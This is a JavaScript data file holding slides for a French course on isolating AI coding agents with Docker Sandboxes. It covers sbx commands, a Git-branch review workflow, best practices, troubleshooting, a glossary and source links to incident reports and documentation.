  {id:'p-demo', t:'steps', title:'Démonstration avec Claude Code', items:[['Lancer','une commande crée la sandbox','Une seule commande suffit.'],['Démarrer','Claude Code tourne dans la VM','Il s\'ouvre directement dans la sandbox.'],['Demander','on lui confie une tâche','Une vraie tâche de développement.'],['Laisser faire','dépendances, compilation, tests','Il enchaîne tout seul, sans toucher à ta machine.'],['Vérifier','depuis le terminal de l\'hôte','`docker ps` sur l\'hôte ne montre pas ses conteneurs.']]},
  {id:'p-check', t:'term', title:'Vérifier l\'isolation depuis l\'hôte', body:['Depuis le terminal de l\'hôte : les conteneurs créés par l\'agent n\'apparaissent pas dans `docker ps`.'],
    lines:[{c:'docker ps'},{c:'# seulement les conteneurs de l\'hôte', comment:true},{c:'sbx ls'},{c:'# les sandboxes et leur dossier de projet', comment:true},{c:'sbx policy log'},{c:'# requêtes autorisées et bloquées', comment:true}]},
  {id:'p-cmds', t:'table', title:'Les commandes à connaître', head:['Commande','À quoi elle sert'], rows:[
    ['`sbx`','tableau de bord : sandboxes, réseau, autorisations en un clic'],
    ['`sbx ls`','lister les sandboxes et leur dossier'],
    ['`sbx port publish NOM 9000:8000`','ouvrir dans le navigateur un serveur lancé dans la sandbox'],
    ['`sbx exec -it NOM bash`','entrer dans la sandbox pour déboguer'],
    ['`sbx policy allow network --sandbox NOM DOMAINE`','ouvrir un domaine pour une seule sandbox'],
    ['`sbx rm NOM`, puis `sbx run`','repartir de zéro, sans risque pour le projet']]},
  {id:'p-port', t:'term', title:'Voir un serveur de dev dans le navigateur', body:['Par défaut, un serveur lancé dans la sandbox est **injoignable** depuis l\'hôte. On publie son port, sandbox par sandbox.'],
    lines:[{c:'# dans la sandbox, un serveur écoute sur le port 8000', comment:true},{c:'sbx port publish lab-pret 9000:8000', o:['Published 127.0.0.1:9000 -> 8000/tcp4']},{c:'sbx port ls lab-pret', o:['HOST IP     HOST PORT   SANDBOX PORT   PROTOCOL','127.0.0.1   9000        8000           tcp4']},{c:'# http://localhost:9000 s\'ouvre dans le navigateur', comment:true}]},
  {id:'p-headless', t:'term', title:'Sans interface : le mode headless', body:['Avec `-p`, Claude exécute la consigne, affiche sa réponse et s\'arrête. Dans une boucle, il enchaîne les tâches pendant des heures : c\'est l\'idée des boucles dites « Ralph ».'],
    lines:[{c:'sbx exec lab-pret claude -p "Combien de tests contient test_notes.py ?"', o:['Le fichier test_notes.py contient 3 tests.']},{c:'# une spécification après l\'autre :', comment:true},{c:'foreach ($s in ls specs\\*.md) { sbx exec mon-projet claude -p (cat $s -Raw) }'}]},
  {id:'p-harness', t:'bullets', title:'Un agent qui vérifie son propre travail', kicker:'Pour tourner longtemps', lead:'Plus l\'agent peut **se vérifier seul**, plus il peut travailler longtemps sans te faire perdre de temps.',
    items:[['Une spec solide','se faire questionner par l\'agent jusqu\'à lever toute ambiguïté'],['Des tests','unitaires et de bout en bout'],['Build et typage','le projet compile, les types sont justes'],['Lint','style et erreurs courantes'],['L\'interface','un navigateur piloté : Playwright, agent-browser'],['La relecture','toujours humaine, à la fin']]},
  {id:'p-git', t:'learn', title:'Toujours sur une branche', diagram:'gitWorkflow',
    body:['L\'agent travaille sur une **branche dédiée**. Tu relis le `git diff`, tu lances les tests, puis tu fusionnes ou tu jettes.']},
  {id:'p-flow', t:'steps', title:'Le workflow recommandé', items:[['Branche','créer une branche Git','`git switch -c agent/ma-tache`'],['Sandbox','lancer sur le projet','`sbx run claude` depuis le dossier du projet.'],['Tâche','donner un objectif précis','Clair et limité : « ajoute des tests à utils.py ».'],['Diff','relire les modifications','`git diff` : tu relis chaque changement.'],['Tests','les lancer dans la sandbox','Ils tournent avec le Docker privé de l\'agent.'],['Décision','valider ou jeter','`git merge` si c\'est bon, sinon on supprime la branche.']]},
  {id:'p-cloud', t:'learn', title:'Local ou cloud', diagram:'localCloud',
    body:['Sur ta machine pour le quotidien, ou sur l\'infrastructure de Docker pour les tâches longues et parallèles.','Identifiants et politique réseau **séparés** entre les deux.']},
  {id:'p-good', t:'bullets', title:'Bonnes pratiques', items:[['Deny by default','ouvrir au cas par cas'],['Jetons limités','en durée et en périmètre'],['Pas de dossiers perso','monter le projet seulement'],['Faire le ménage','supprimer les sandboxes inutiles'],['Mettre à jour','sbx et Docker Desktop'],['Garder les garde-fous','ne pas les couper pour aller vite']]},
  {id:'p-debug', t:'table', title:'Dépannage', head:['Symptôme','Cause probable','Piste'], rows:[
    ['La sandbox ne démarre pas','Virtualisation désactivée','L\'activer dans le BIOS/UEFI'],['L\'agent ne joint pas son API','Politique trop stricte','Autoriser le domaine avec `sbx policy`'],
    ['Pas de clé dans la requête','Flux passé par le proxy transparent','Vérifier que c\'est du HTTP(S)'],['Nom d\'agent inconnu','CLI sbx trop ancien','Mettre à jour sbx']]},
  {id:'p-compare', t:'table', title:'Comparer les approches', head:['Approche','Avantages','Limites'], rows:[
    ['Agent directement sur la machine','Simple, rapide','Accès total : risque élevé'],['Conteneur classique','Léger, familier','Noyau partagé, Docker imbriqué délicat'],
    ['VM complète','Isolation forte','Lourde, lente à préparer'],['Docker Sandbox','Isolation forte et légère, Docker privé, réseau et clés contrôlés','Outil récent, certaines fonctions expérimentales']]}
]},

{ id:'c11', part:null, title:'Conclusion', desc:'Ce qu\'il faut retenir, glossaire, sources.', icon:'i-trophy', slides:[
  {id:'z-recap', t:'recap', title:'Ce qu\'il faut retenir', items:[
    'Un conteneur = un **processus isolé** par namespaces et cgroups, sur **le noyau de l\'hôte**',
    'Pour un agent autonome, le **noyau partagé** et `docker.sock` sont des risques',
    'Les menaces : **injection de prompt**, fuite de secrets, erreurs, dépendances piégées',
    'Une Docker Sandbox donne à l\'agent **une microVM**, un **Docker privé** et **le seul dossier du projet**',
    'Le **proxy de l\'hôte** filtre le réseau (**deny by default**) et ajoute les **clés**, qui n\'entrent jamais dans la VM',
    'La sandbox ne remplace ni **Git**, ni la **revue de code**, ni une bonne gestion des secrets']},
  {id:'z-eight', t:'table', title:'Les huit idées à retenir', head:['Thème','Idée essentielle'], rows:[
    ['Problème','les agents IA peuvent endommager le système et exposer des secrets'],['Solution','Docker Sandbox crée un environnement isolé pour les agents'],
    ['Architecture','l\'isolation repose sur des machines virtuelles, pas sur de simples conteneurs'],['Fonctionnalités','fichiers synchronisés, identifiants injectés, Docker indépendant, contrôle réseau'],
    ['Évolution','Docker Sandbox existe aussi en outil CLI autonome : SBX'],['Utilisation','les agents travaillent en autonomie dans la sandbox'],
    ['Limites','ressources, compatibilité variable, fichiers du projet non protégés'],['Perspectives','l\'isolation devient une brique de l\'infrastructure des agents']]},
  {id:'z-future', t:'key', kicker:'Perspectives', text:'Isoler les agents IA pourrait devenir **aussi essentiel** que l\'orchestration des conteneurs l\'a été.', sub:'Exécution locale, isolation par VM, Docker indépendant, personnalisation, et un écosystème qui grandit avec MCP et les Agent Skills.'},
  {id:'z-gloss', t:'glossary', title:'Glossaire', items:[
    ['Agent IA','programme qui utilise un modèle de langage pour agir seul'],['microVM','machine virtuelle très légère, avec son propre noyau'],['Sandbox','environnement isolé pour du code non fiable'],
    ['Namespace','vue isolée du système pour un processus'],['cgroup','limite de CPU, mémoire, E/S'],['Proxy','intermédiaire qui filtre le trafic'],
    ['Injection de prompt','consigne cachée dans des données lues par l\'agent'],['Deny by default','tout est interdit sauf ce qui est autorisé'],['Exfiltration','sortie non autorisée de données']]},
  {id:'z-press', t:'sources', title:'Articles et incidents', items:[
    ['Docker Sandboxes vs. Containers (blog Docker)','https://www.docker.com/blog/docker-sandboxes-vs-containers/'],
    ['The Untrusted Autonomous Workload and AI Sandboxes (blog Docker)','https://www.docker.com/blog/untrusted-autonomous-workload-ai-sandboxes/'],
    ['Introducing Cloud Sandboxes (blog Docker)','https://www.docker.com/blog/introducing-cloud-sandboxes/'],
    ['Replit : un agent efface une base de production (Fortune)','https://fortune.com/2025/07/23/ai-coding-tool-replit-wiped-database-called-it-a-catastrophic-failure/'],
    ['Gemini CLI efface des fichiers (OCDE, incidents IA)','https://oecd.ai/en/incidents/2025-07-25-03b9'],
    ['Amazon Q : une consigne d\'effacement publiée (The Register)','https://www.theregister.com/2025/07/24/amazon_q_ai_prompt/'],
    ['Bulletin de sécurité AWS-2025-015','https://aws.amazon.com/security/security-bulletins/AWS-2025-015/'],
    ['CVE-2025-9074 : la faille de Docker Desktop (The Register)','https://www.theregister.com/2025/08/26/docker_desktop_bug/'],
    ['Failles runc de novembre 2025 (CNCF)','https://www.cncf.io/blog/2025/11/28/runc-container-breakout-vulnerabilities-a-technical-overview/'],
    ['CVE-2024-21626 « Leaky Vessels » (NVD)','https://nvd.nist.gov/vuln/detail/CVE-2024-21626'],
    ['CVE-2019-5736 (NVD)','https://nvd.nist.gov/vuln/detail/CVE-2019-5736']]},
  {id:'z-src', t:'sources', title:'Sources'},
  {id:'z-end', t:'end', text:'Isole ton agent. **Garde la main.**'}
]}
],
sources:[
  ['Docker Sandboxes (documentation)','https://docs.docker.com/ai/sandboxes/'],
  ['Installer sbx','https://docs.docker.com/ai/sandboxes/install/'],
  ['Couches d\'isolation','https://docs.docker.com/ai/sandboxes/security/isolation/'],
  ['Ancienne version dans Docker Desktop (dépréciée)','https://docs.docker.com/ai/sandboxes/docker-desktop/'],
  ['Démarrer avec Docker Sandboxes','https://docs.docker.com/ai/sandboxes/get-started/'],
  ['Modèle de sécurité','https://docs.docker.com/ai/sandboxes/security/'],
  ['Politiques réseau','https://docs.docker.com/ai/sandboxes/network-policies'],
  ['Why MicroVMs (blog Docker)','https://www.docker.com/blog/why-microvms-the-architecture-behind-docker-sandboxes/'],
  ['Brand guidelines Docker','https://www.docker.com/company/newsroom/media-resources/']
]
};
